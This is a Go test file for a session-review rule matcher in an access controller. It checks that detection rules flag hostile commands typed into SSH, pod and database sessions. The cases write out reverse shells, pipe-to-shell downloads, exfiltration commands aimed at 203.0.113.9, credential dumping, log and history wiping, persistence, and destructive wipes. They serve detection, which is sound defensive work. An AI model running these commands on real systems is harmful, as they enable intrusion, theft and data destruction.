package review

import (
	"slices"
	"strings"
	"testing"
	"time"

	"k8s.io/apimachinery/pkg/types"

	accessv1 "github.com/openova-io/openova/core/controllers/access/api/v1alpha1"
)

// shippedFile is the rule file the chart ships to the controller.
const shippedFile = "../../../../../platform/guacamole/chart/files/review-rules.yaml"

const testUID = types.UID("5b0f6f0e-6f1e-4c58-9d0c-0d6b1f1f3a11")

var testStart = time.Date(2026, 12, 1, 9, 0, 0, 0, time.UTC)

func shipped(t *testing.T) *Rules {
	t.Helper()
	r, err := Load(shippedFile)
	if err != nil {
		t.Fatalf("load %s: %v", shippedFile, err)
	}
	return r
}

// clock is a matcher clock that reads the offset it is set to.
type clock struct{ off time.Duration }

func (c *clock) now() time.Time { return testStart.Add(c.off) }

// typeKeys sends the line as key presses and releases, the way the gateway
// relays them: a printable ASCII character as itself, any other character as
// a Unicode keysym.
func typeKeys(m *Matcher, uid types.UID, line string) {
	for _, r := range line {
		sym := int(r)
		if r < 0x20 || r > 0x7e {
			sym = symUnicode + int(r)
		}
		m.Key(uid, sym, true)
		m.Key(uid, sym, false)
	}
}

// typeLine types the line and Return, and reports what Return reported.
func typeLine(m *Matcher, uid types.UID, line string) bool {
	typeKeys(m, uid, line)
	found := m.Key(uid, symReturn, true)
	m.Key(uid, symReturn, false)
	return found
}

func ruleIDs(fs []accessv1.ReviewFinding) []string {
	ids := []string{}
	for _, f := range fs {
		ids = append(ids, f.RuleID)
	}
	slices.Sort(ids)
	return ids
}

func TestShippedFile(t *testing.T) {
	r := shipped(t)
	var got []string
	for _, u := range r.rules {
		got = append(got, u.id)
	}
	want := []string{
		"log-cleared", "security-agent-stopped", "admin-account-created", "credentials-dumped",
		"private-key-printed", "bulk-copy-out", "history-wiped", "cluster-secrets-read",
		"persistence-added", "firewall-changed", "tool-downloaded", "reverse-shell",
		"destructive-wipe", "database-bulk-export", "database-privilege-granted",
		"database-audit-disabled", "database-schema-dropped",
	}
	if !slices.Equal(got, want) {
		t.Fatalf("rules %v, want %v", got, want)
	}
	if len(r.redactions) != 9 || len(r.prompts) != 1 {
		t.Fatalf("%d redactions and %d prompts, want 9 and 1", len(r.redactions), len(r.prompts))
	}
	for _, u := range r.rules {
		if strings.HasPrefix(u.id, "database-") != slices.Equal(u.kinds, []string{accessv1.KindDatabase}) {
			t.Errorf("rule %s reads kinds %v", u.id, u.kinds)
		}
	}
}

// TestShippedRules runs every rule of the shipped file against lines that
// must make it, and lines close to them that must not; want is the exact set
// of rules a line makes.
func TestShippedRules(t *testing.T) {
	const (
		ssh = accessv1.KindSSH
		pod = accessv1.KindPod
		db  = accessv1.KindDatabase
	)
	cases := []struct {
		kind    string
		printed bool
		line    string
		want    []string
	}{
		{ssh, false, "truncate -s 0 /var/log/syslog", []string{"log-cleared"}},
		{ssh, false, "rm -f /var/log/auth.log", []string{"log-cleared"}},
		{ssh, false, "> /var/log/wtmp", []string{"log-cleared"}},
		{ssh, false, "journalctl --vacuum-time=1s", []string{"log-cleared"}},
		{ssh, false, "tail -f /var/log/syslog", nil},
		{ssh, false, "echo hi >> /var/log/app.log", nil},

		{ssh, false, "systemctl stop auditd", []string{"security-agent-stopped"}},
		{ssh, false, "sudo systemctl disable --now falco", []string{"security-agent-stopped"}},
		{ssh, false, "setenforce 0", []string{"security-agent-stopped"}},
		{ssh, false, "auditctl -e 0", []string{"security-agent-stopped"}},
		{pod, false, "pkill -9 falco", []string{"security-agent-stopped"}},
		{ssh, false, "systemctl status auditd", nil},
		{ssh, false, "systemctl restart nginx", nil},

		{ssh, false, "useradd -m -G sudo eve", []string{"admin-account-created"}},
		{ssh, false, "usermod -aG wheel eve", []string{"admin-account-created"}},
		{ssh, false, "echo 'eve ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers", []string{"admin-account-created"}},
		{pod, false, "kubectl create clusterrolebinding eve --clusterrole=cluster-admin --user=eve", []string{"admin-account-created"}},
		{ssh, false, "useradd -m eve", nil},
		{ssh, false, "usermod -s /bin/bash eve", nil},
		{ssh, false, "useradd -m -G docker eve", nil},

		{ssh, false, "cat /etc/shadow", []string{"credentials-dumped"}},
		{ssh, false, "base64 ~/.aws/credentials", []string{"credentials-dumped"}},
		{ssh, false, "secretsdump.py corp/admin@10.0.0.5", []string{"credentials-dumped"}},
		{ssh, false, "tar czf /tmp/k.tgz ~/.ssh/id_ed25519", []string{"credentials-dumped"}},
		{ssh, false, "cat ~/.ssh/id_ed25519.pub", nil},
		{ssh, false, "ls -l /etc/shadow", nil},

		{ssh, true, "-----BEGIN OPENSSH PRIVATE KEY-----", []string{"private-key-printed"}},
		{pod, true, "-----BEGIN RSA PRIVATE KEY-----", []string{"private-key-printed"}},
		{ssh, true, "-----BEGIN PRIVATE KEY-----", []string{"private-key-printed"}},
		{ssh, true, "-----BEGIN PUBLIC KEY-----", nil},
		{ssh, true, "-----BEGIN CERTIFICATE-----", nil},
		{ssh, false, "-----BEGIN OPENSSH PRIVATE KEY-----", nil},

		{ssh, false, "scp -r /srv/data eve@203.0.113.9:/tmp/", []string{"bulk-copy-out"}},
		{ssh, false, "tar czf - /srv | nc 203.0.113.9 4444", []string{"bulk-copy-out"}},
		{ssh, false, "curl -T dump.sql https://203.0.113.9/up", []string{"bulk-copy-out"}},
		{ssh, false, "scp eve@203.0.113.9:/tmp/report.pdf .", nil},
		{ssh, false, "rsync -a /srv/a /srv/b", nil},

		{ssh, false, "history -c", []string{"history-wiped"}},
		{pod, false, "unset HISTFILE", []string{"history-wiped"}},
		{ssh, false, "export HISTFILE=/dev/null", []string{"history-wiped"}},
		{ssh, false, "rm -f ~/.bash_history", []string{"history-wiped"}},
		{ssh, false, "ln -sf /dev/null ~/.bash_history", []string{"history-wiped"}},
		{ssh, false, "cat /dev/null > ~/.zsh_history", []string{"history-wiped"}},
		{ssh, true, "eve@web-1:~$ history -c", []string{"history-wiped"}},
		{ssh, false, "history | tail", nil},
		{ssh, false, "cat ~/.bash_history", nil},
		{ssh, false, "history", nil},
		{ssh, false, "echo x >> ~/.bash_history", nil},
		{ssh, true, "run history -c to clear it", nil},

		{pod, false, "kubectl get secret -n kube-system -o yaml", []string{"cluster-secrets-read"}},
		{pod, false, "kubectl -n prod get secrets", []string{"cluster-secrets-read"}},
		{pod, false, "kubectl get secret/db-creds -o json", []string{"cluster-secrets-read"}},
		{pod, false, "cat /var/run/secrets/kubernetes.io/serviceaccount/token", []string{"cluster-secrets-read"}},
		{pod, false, "bao kv get secret/app", []string{"cluster-secrets-read"}},
		{pod, false, "kubectl get pods", nil},
		{pod, false, "kubectl get secretstores", nil},
		{pod, false, "kubectl create secret generic x --from-file=a", nil},

		{ssh, false, "crontab -e", []string{"persistence-added"}},
		{ssh, false, "echo '* * * * * /tmp/x' | crontab -", []string{"persistence-added"}},
		{ssh, false, "systemctl enable backdoor.service", []string{"persistence-added"}},
		{ssh, false, "echo ssh-ed25519 AAAA eve >> ~/.ssh/authorized_keys", []string{"persistence-added"}},
		{ssh, false, "cp /tmp/x.service /etc/systemd/system/", []string{"persistence-added"}},
		{ssh, false, "crontab -l", nil},
		{ssh, false, "cat ~/.bashrc", nil},
		{ssh, false, "cp ~/.bashrc /tmp/", nil},

		{ssh, false, "iptables -F", []string{"firewall-changed"}},
		{ssh, false, "iptables -P INPUT ACCEPT", []string{"firewall-changed"}},
		{ssh, false, "ufw disable", []string{"firewall-changed"}},
		{ssh, false, "nft flush ruleset", []string{"firewall-changed"}},
		{ssh, false, "firewall-cmd --add-port=4444/tcp", []string{"firewall-changed"}},
		{ssh, false, "iptables -L -n", nil},
		{ssh, false, "ufw status", nil},

		{ssh, false, "curl -fsSL https://203.0.113.9/x.sh | bash", []string{"tool-downloaded"}},
		{pod, false, "wget -qO- http://203.0.113.9/i | sh", []string{"tool-downloaded"}},
		{ssh, false, "curl -o /tmp/t https://203.0.113.9/t && chmod +x /tmp/t", []string{"tool-downloaded"}},
		{ssh, false, "chmod 777 /tmp/payload", []string{"tool-downloaded"}},
		{ssh, false, "curl -fsSL https://203.0.113.9/x.sh -o x.sh", nil},
		{ssh, false, "chmod +x ./deploy.sh", nil},
		{ssh, false, "curl -s https://api.example.com/v1 | jq .", nil},

		{ssh, false, "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", []string{"reverse-shell"}},
		{ssh, false, "nc -e /bin/sh 203.0.113.9 4444", []string{"reverse-shell"}},
		{ssh, false, "mkfifo /tmp/f; sh -i < /tmp/f 2>&1 | nc 203.0.113.9 4444 > /tmp/f", []string{"reverse-shell"}},
		{pod, false, "socat TCP:203.0.113.9:4444 EXEC:/bin/bash", []string{"reverse-shell"}},
		{ssh, false, `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("203.0.113.9",4444));os.dup2(s.fileno(),0);subprocess.call(["/bin/sh","-i"])'`, []string{"reverse-shell"}},
		{ssh, false, "nc -zv db 5432", nil},
		{ssh, false, "ls /dev/tcp", nil},
		{ssh, false, "socat - TCP:db:5432", nil},

		{ssh, false, "rm -rf /", []string{"destructive-wipe"}},
		{ssh, false, "rm -rf --no-preserve-root /", []string{"destructive-wipe"}},
		{ssh, false, "sudo rm -rf /etc/*", []string{"destructive-wipe"}},
		{ssh, false, "mkfs.ext4 /dev/sda1", []string{"destructive-wipe"}},
		{ssh, false, "dd if=/dev/zero of=/dev/sda bs=1M", []string{"destructive-wipe"}},
		{ssh, false, ":(){ :|:& };:", []string{"destructive-wipe"}},
		{ssh, false, "rm -rf /tmp/build", nil},
		{ssh, false, "rm -rf /var/tmp/x", nil},
		{ssh, false, "dd if=/dev/sda of=disk.img", nil},

		{db, false, `\copy customers to '/tmp/c.csv' csv`, []string{"database-bulk-export"}},
		{db, false, "COPY customers TO STDOUT;", []string{"database-bulk-export"}},
		{db, false, "SELECT * FROM cards INTO OUTFILE '/tmp/c';", []string{"database-bulk-export"}},
		{db, false, `\o /tmp/out.txt`, []string{"database-bulk-export"}},
		{db, false, "SELECT * FROM customers LIMIT 10;", nil},
		{db, false, "COPY customers FROM '/tmp/in.csv';", nil},

		{db, false, "GRANT ALL PRIVILEGES ON DATABASE app TO eve;", []string{"database-privilege-granted"}},
		{db, false, "ALTER ROLE eve WITH SUPERUSER;", []string{"database-privilege-granted"}},
		{db, false, "CREATE USER eve WITH SUPERUSER PASSWORD 'x';", []string{"database-privilege-granted"}},
		{db, false, "ALTER ROLE eve SET search_path = app;", nil},
		{db, false, "REVOKE ALL ON app FROM eve;", nil},

		{db, false, "ALTER SYSTEM SET log_statement = 'none';", []string{"database-audit-disabled"}},
		{db, false, "SET pgaudit.log TO 'none';", []string{"database-audit-disabled"}},
		{db, false, "SET GLOBAL general_log = 'OFF';", []string{"database-audit-disabled"}},
		{db, false, "DROP EXTENSION pgaudit;", []string{"database-audit-disabled"}},
		{db, false, "SET log_min_duration_statement = -1;", []string{"database-audit-disabled"}},
		{db, false, "SET sql_log_off = ON;", []string{"database-audit-disabled"}},
		{db, false, "SHOW log_statement;", nil},
		{db, false, "SET log_statement = 'all';", nil},
		{db, false, "SET log_min_duration_statement = 0;", nil},
		{db, false, "SET sql_log_off = OFF;", nil},

		{db, false, "DROP TABLE customers;", []string{"database-schema-dropped"}},
		{db, false, "TRUNCATE payments;", []string{"database-schema-dropped"}},
		{db, false, "DELETE FROM customers;", []string{"database-schema-dropped"}},
		{db, true, "app=> drop database app;", []string{"database-schema-dropped"}},
		{db, false, "DELETE FROM customers WHERE id = 7;", nil},
		{db, false, "DROP INDEX idx_a;", nil},

		// A rule reads only sessions to the kinds it names.
		{ssh, false, "DROP TABLE customers;", nil},
		{db, false, "history -c", nil},
	}
	rules := shipped(t)
	for _, c := range cases {
		m := New(rules, (&clock{off: 5 * time.Second}).now)
		m.Begin(testUID, Session{Namespace: "acme", Name: "s-1", Kind: c.kind, Start: testStart, Keys: true})
		if c.printed {
			m.Terminal(testUID, "1", []byte(c.line+"\r\n"))
		} else {
			typeLine(m, testUID, c.line)
		}
		want := slices.Clone(c.want)
		if want == nil {
			want = []string{}
		}
		if got := ruleIDs(m.Findings(testUID)); !slices.Equal(got, want) {
			t.Errorf("%s %q (printed %v): rules %v, want %v", c.kind, c.line, c.printed, got, want)
		}
	}
}

func TestRedact(t *testing.T) {
	cases := []struct{ in, want string }{
		{"git clone https://eve:hunter2@git.example.com/r.git", "git clone https://eve:[redacted]@git.example.com/r.git"},
		{"git clone https://git.example.com:8443/r.git", "git clone https://git.example.com:8443/r.git"},
		{"curl -H 'Authorization: Bearer abcdefgh.ijk' https://x", "curl -H 'Authorization: Bearer [redacted]' https://x"},
		{"the bearer of bad news", "the bearer of bad news"},
		{"echo eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJldmUifQ.c2lnbmF0dXJl", "echo [redacted]"},
		{`export DB_PASSWORD="hunter 2"`, "export DB_PASSWORD=[redacted]"},
		{"the password is long", "the password is long"},
		{"ALTER ROLE eve WITH PASSWORD 'hunter2';", "ALTER ROLE eve WITH PASSWORD [redacted];"},
		{"mysql -u root -phunter2 app", "mysql -u root -p[redacted] app"},
		{"mysql -u root -p app", "mysql -u root -p app"},
		{"Enter passphrase for key '/home/eve/.ssh/id_ed25519': correct horse", "Enter passphrase for key '/home/eve/.ssh/id_ed25519': [redacted]"},
		{"card 4111 1111 1111 1111 ok", "card [card] ok"},
		{"echo " + strings.Repeat("QUJD", 13), "echo [redacted]"},
	}
	r := shipped(t)
	for _, c := range cases {
		if got := r.Redact(c.in); got != c.want {
			t.Errorf("Redact(%q) = %q, want %q", c.in, got, c.want)
		}
	}
}

func TestExcerpt(t *testing.T) {
	r := shipped(t)
	re := r.rules[slices.IndexFunc(r.rules, func(u rule) bool { return u.id == "history-wiped" })].typed

	long := strings.Repeat("ab ", 80) + "API_TOKEN=s3cr3tv4lue " + strings.Repeat("cd ", 8) + "; history -c" + strings.Repeat(" ef", 60)
	got := r.excerpt(long, re)
	if n := len([]rune(got)); n != MaxExcerpt {
		t.Fatalf("excerpt of %d runes, want %d", n, MaxExcerpt)
	}
	if !strings.HasPrefix(got, "OKEN=[redacted] cd ") || !strings.Contains(got, "; history -c") || strings.Contains(got, "s3cr3t") {
		t.Fatalf("excerpt %q does not start 40 runes before the match on the redacted line", got)
	}

	tail := strings.Repeat("ab ", 100) + "; history -c"
	if got := r.excerpt(tail, re); got != tail[len(tail)-MaxExcerpt:] {
		t.Fatalf("excerpt %q, want the last %d runes", got, MaxExcerpt)
	}
	if got := r.excerpt("history -c # token=abc", re); got != "history -c # token=[redacted]" {
		t.Fatalf("short excerpt %q", got)
	}
	wide := strings.Repeat("é", 250) + "; history -c"
	if got := r.excerpt(wide, re); len([]rune(got)) != MaxExcerpt || !strings.HasSuffix(got, "; history -c") {
		t.Fatalf("excerpt of a multi-byte line %q", got)
	}
}

func TestParse(t *testing.T) {
	const head = "schema: openova.io/access-review-rules/v1\n"
	const ok = "rules:\n- id: a\n  title: A\n  severity: low\n  match: {stream: keys, anchor: command, pattern: 'x'}\n"
	cases := []struct{ name, file, err string }{
		{"unknown field", head + ok + "extra: 1\n", "unknown field"},
		{"schema", "schema: v0\n" + ok, `schema "v0"`},
		{"no rules", head, "no rules"},
		{"bad id", head + "rules:\n- id: A_1\n  title: A\n  severity: low\n  match: {stream: keys, anchor: command, pattern: 'x'}\n", `rule id "A_1" is not`},
		{"id twice", head + "prompts:\n- {id: a, pattern: 'p'}\n" + ok, `id "a" is used twice`},
		{"bad pattern", head + "rules:\n- id: a\n  title: A\n  severity: low\n  match: {stream: keys, anchor: command, pattern: 'x('}\n", "rule a: error parsing regexp"},
		{"empty match", head + "rules:\n- id: a\n  title: A\n  severity: low\n  match: {stream: keys, anchor: command, pattern: 'x*'}\n", "rule a matches an empty line"},
		{"no title", head + "rules:\n- id: a\n  severity: low\n  match: {stream: keys, anchor: command, pattern: 'x'}\n", "a title of 1-200 bytes"},
		{"long title", head + "rules:\n- id: a\n  title: " + strings.Repeat("t", 201) + "\n  severity: low\n  match: {stream: keys, anchor: command, pattern: 'x'}\n", "a title of 1-200 bytes"},
		{"severity", head + "rules:\n- id: a\n  title: A\n  severity: urgent\n  match: {stream: keys, anchor: command, pattern: 'x'}\n", `severity "urgent"`},
		{"kind", head + "rules:\n- id: a\n  title: A\n  severity: low\n  kinds: [vm]\n  match: {stream: keys, anchor: command, pattern: 'x'}\n", `unknown kind "vm"`},
		{"kind twice", head + "rules:\n- id: a\n  title: A\n  severity: low\n  kinds: [ssh, ssh]\n  match: {stream: keys, anchor: command, pattern: 'x'}\n", `kind "ssh" twice`},
		{"stream", head + "rules:\n- id: a\n  title: A\n  severity: low\n  match: {stream: video, anchor: command, pattern: 'x'}\n", `stream "video"`},
		{"anchor", head + "rules:\n- id: a\n  title: A\n  severity: low\n  match: {stream: keys, anchor: line, pattern: 'x'}\n", `anchor "line"`},
		{"redaction", head + "redactions:\n- {id: r, pattern: '[', replace: 'x'}\n" + ok, "redaction r: error parsing regexp"},
		{"prompt id", head + "prompts:\n- {id: '', pattern: 'p'}\n" + ok, `prompt id "" is not`},
	}
	for _, c := range cases {
		_, err := Parse([]byte(c.file))
		if err == nil || !strings.Contains(err.Error(), c.err) {
			t.Errorf("%s: error %v, want one with %q", c.name, err, c.err)
		}
	}
	if _, err := Load("testdata-absent.yaml"); err == nil || !strings.Contains(err.Error(), "review rules:") {
		t.Errorf("Load of an absent file: error %v", err)
	}

	r, err := Parse([]byte(head + ok))
	if err != nil {
		t.Fatalf("a valid file: %v", err)
	}
	if !r.rules[0].applies(accessv1.KindSSH) || !r.rules[0].applies(accessv1.KindDatabase) || !r.rules[0].applies(accessv1.KindPod) {
		t.Fatalf("a rule that names no kinds must apply to all")
	}
	if r.Redact("token=abc") != "token=abc" {
		t.Fatalf("a file without redactions changed a line")
	}
}
